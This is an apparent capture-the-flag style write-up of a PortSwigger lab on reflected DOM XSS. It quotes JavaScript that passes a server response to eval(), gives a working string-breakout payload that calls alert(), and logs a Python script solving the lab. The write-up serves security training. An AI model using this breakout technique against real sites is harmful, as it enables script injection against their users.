# Lab: Reflected DOM XSS

### Instructions

This lab demonstrates a reflected DOM vulnerability. Reflected DOM vulnerabilities occur when the server-side application processes data from a request and echoes the data in the response. A script on the page then processes the reflected data in an unsafe way, ultimately writing it to a dangerous sink.

To solve this lab, create an injection that calls the `alert()` function. 

### Solution

Looking at the page source we find a JS file:

```
/resources/js/searchResults.js
```

```js
function search(path) {
    var xhr = new XMLHttpRequest();
    xhr.onreadystatechange = function() {
        if (this.readyState == 4 && this.status == 200) {
            eval('var searchResultsObj = ' + this.responseText);
            displaySearchResults(searchResultsObj);
        }
    };
<SNIP>    
```

This takes the response returned by the server (`this.responseText`) and uses `eval()` to execute it as JavaScript.

This allows an attacker to manipulate how the browser interprets the response, potentially breaking out of the intended string and injecting JavaScript code.

We can confirm this with the following payload:

```js
\"-alert(1)}//
```

Which solves the lab.

### Python Solution

See `xss_12.py`.

```
┌──(ryan㉿kali)-[~/PortSwigger_Labs/Cross-Site_Scripting/XSS_12_reflected_dom_xss]
└─$ python xss_12.py https://0acc00310420c65880ee8528008100cd.web-security-academy.net/
[*] Performing XSS to trigger an alert
[+] Payload is: \"-alert(1)}//
[+] Lab solved!
```
